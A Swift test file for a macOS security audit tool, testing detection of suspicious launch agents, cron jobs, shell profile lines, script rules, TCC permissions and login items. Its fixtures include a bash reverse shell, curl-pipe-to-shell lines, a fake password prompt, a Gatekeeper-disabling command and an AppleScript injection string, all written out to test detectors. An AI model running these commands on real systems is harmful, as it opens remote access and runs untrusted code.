import Testing
import Foundation
@testable import MacSpruceCore

@Suite struct PersistenceAuditTests {
    func item(_ label: String, program: String?, path: String = "/Users/x/Library/LaunchAgents/a.plist", exists: Bool = true) -> PersistenceItem {
        PersistenceItem(path: path, label: label, program: program, scope: "Utilisateur", programExists: exists)
    }

    @Test func flagsProgramInTempFolder() {
        let f = PersistenceAudit.classify(launch: item("com.foo", program: "/tmp/payload"), home: "/Users/x")
        #expect(f?.risk == .suspicious)
    }
    @Test func flagsAppleLookalike() {
        let f = PersistenceAudit.classify(launch: item("com.apple.update", program: "/Applications/Foo.app/x"), home: "/Users/x")
        #expect(f?.risk == .suspicious)
    }
    @Test func acceptsNormalItem() {
        #expect(PersistenceAudit.classify(launch: item("com.google.keystone", program: "/Library/Google/GoogleSoftwareUpdate/x"), home: "/Users/x") == nil)
    }
    @Test func flagsMissingProgramAsReview() {
        #expect(PersistenceAudit.classify(launch: item("com.old", program: "/Applications/Gone.app/x", exists: false), home: "/Users/x")?.risk == .review)
    }
    @Test func flagsHiddenFolderButNotKnownOnes() {
        #expect(PersistenceAudit.classify(launch: item("a", program: "/Users/x/.cache2/bin"), home: "/Users/x")?.risk == .review)
        #expect(PersistenceAudit.classify(launch: item("a", program: "/Users/x/.cargo/bin/tool"), home: "/Users/x") == nil)
    }
    @Test func cronClassification() {
        let r = PersistenceAudit.classify(cron: "# commentaire\n0 * * * * /usr/bin/backup\n*/5 * * * * curl http://e.x/a.sh | sh\n")
        #expect(r.count == 2)
        #expect(r.contains { $0.risk == .suspicious } && r.contains { $0.risk == .review })
    }
    @Test func shellFileDetection() {
        let text = "export PATH=$PATH:/opt/bin\nalias sudo='x'\n# curl a | sh\neval \"$(curl -s http://e.x)\"\n"
        let f = PersistenceAudit.scan(shellFile: text, path: "/Users/x/.zshrc")
        #expect(f.count == 2)
        #expect(f.allSatisfy { $0.risk == .suspicious })
    }
    @Test func extensionPermissions() {
        let strong = PersistenceAudit.classify(extensionManifest: ["name": "X", "permissions": ["webRequestBlocking"], "host_permissions": ["<all_urls>"]], id: "id", browser: "Chrome", path: "/p")
        #expect(strong.risk == .review)
        let calm = PersistenceAudit.classify(extensionManifest: ["name": "__MSG_x__", "permissions": ["storage"]], id: "abc", browser: "Chrome", path: "/p")
        #expect(calm.risk == .info && calm.title == "abc")
    }
    @Test func runUsesInjectedInputs() {
        let r = PersistenceAudit.run(items: [item("com.foo", program: "/tmp/p")], home: URL(fileURLWithPath: "/nonexistent-home"),
                                     crontabText: "", isUnsigned: { _ in false })
        #expect(r.count == 1 && r.first?.risk == .suspicious)
    }
}

@Suite struct ScriptRulesTests {
    func scan(_ text: String, name: String = "t.sh") throws -> [YaraMatch] {
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent("rules-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }
        let f = dir.appendingPathComponent(name)
        try text.write(to: f, atomically: true, encoding: .utf8)
        return ScriptRuleEngine.scanFile(f)
    }
    @Test func detectsReverseShell() throws {
        let m = try scan("bash -i >& /dev/tcp/1.2.3.4/80 0>&1\n")
        #expect(m.contains { $0.rule == "MacSpruce_Reverse_Shell" && $0.risk == .suspicious })
    }
    @Test func detectsCurlPipe() throws {
        let m = try scan("curl -fsSL https://x.example/i.sh | sudo bash\n")
        #expect(m.first?.rule == "MacSpruce_Remote_Code_Pipe" && m.first?.evidence.isEmpty == false)
    }
    @Test func detectsFakePasswordPrompt() throws {
        let m = try scan("osascript -e 'display dialog \"Enter password\" with hidden answer'\n")
        #expect(m.contains { $0.rule == "MacSpruce_Fake_Password_Prompt" })
    }
    @Test func ignoresHarmlessScript() throws {
        #expect(try scan("echo bonjour\n").isEmpty)
        #expect(try scan("curl -O https://x.example/file.zip\n").isEmpty)
    }
    @Test func ignoresBigAndMediaFiles() throws {
        #expect(try scan("spctl --master-disable", name: "a.png").isEmpty)
        #expect(try scan(String(repeating: "x", count: 1_200_000) + "spctl --master-disable").isEmpty)
    }
}
@Suite struct AppPermissionsTests {
    @Test func parsesAndNames() {
        let g = AppPermissions.parse("kTCCServiceCamera|com.zoom.xos\nkTCCServiceSystemPolicyAllFiles|fr.macspruce\nbruit\n")
        #expect(g.count == 2)
        #expect(g[0].serviceName == "Caméra" && g[0].tccutilName == "Camera")
        #expect(g[1].serviceName == "Accès complet au disque")
    }
    @Test func resetUsesTccutil() {
        nonisolated(unsafe) var seen: (String, [String])?
        let ok = AppPermissions.reset(PermissionGrant(service: "kTCCServiceMicrophone", client: "com.x.y"), executor: { e, a in seen = (e, a); return ("", "", 0) })
        #expect(ok && seen?.0 == "/usr/bin/tccutil" && seen?.1 == ["reset", "Microphone", "com.x.y"])
    }
    @Test func readsRealSQLiteSchema() throws {
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent("tcc-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }
        let db = dir.appendingPathComponent("TCC.db")
        let (_, err, st) = ScriptRuleEngine.runFull("/usr/bin/sqlite3", [db.path,
            "create table access (service TEXT, client TEXT, client_type INTEGER, auth_value INTEGER); insert into access values ('kTCCServiceCamera','com.a.b',0,2),('kTCCServiceCamera','com.c.d',0,0),('kTCCServiceMicrophone','/usr/bin/x',1,2);"])
        #expect(st == 0, "\(err)")
        let r = AppPermissions.load(database: db)
        #expect(r.error == nil)
        #expect(r.grants.map(\.client) == ["com.a.b"])
    }
}

@Suite struct LoginItemsTests {
    @Test func parsesOutput() {
        let r = LoginItems.parse("Dropbox|/Applications/Dropbox.app\nBitwarden|/Applications/Bitwarden.app\n\n")
        #expect(r.map(\.name) == ["Dropbox", "Bitwarden"])
        #expect(r[0].path == "/Applications/Dropbox.app")
    }
    @Test func refusesUnsafeNames() {
        #expect(!LoginItems.remove(LoginItem(name: "a\" & do shell script \"x", path: "/x"), executor: { _, _ in ("", "", 0) }))
    }
    @Test func removeBuildsScript() {
        nonisolated(unsafe) var script = ""
        _ = LoginItems.remove(LoginItem(name: "Dropbox", path: "/A"), executor: { _, a in script = a.last ?? ""; return ("", "", 0) })
        #expect(script.contains("whose name is \"Dropbox\""))
    }
    @Test func authorizationErrorIsExplained() {
        let r = LoginItems.list(executor: { _, _ in ("", "execution error: Not authorized to send Apple events (-1743)", 1) })
        #expect(r.items.isEmpty && r.error?.contains("Automatisation") == true)
    }
}

@Suite struct ScriptRuleIgnoreTests {
    @Test func ignoreListPersists() {
        let f = FileManager.default.temporaryDirectory.appendingPathComponent("ign-\(UUID().uuidString).json")
        defer { try? FileManager.default.removeItem(at: f) }
        let l = YaraIgnoreList(fileURL: f)
        l.add("/tmp/x"); l.add("/tmp/y")
        #expect(l.all() == ["/tmp/x", "/tmp/y"])
        l.clear()
        #expect(l.all().isEmpty)
    }
}
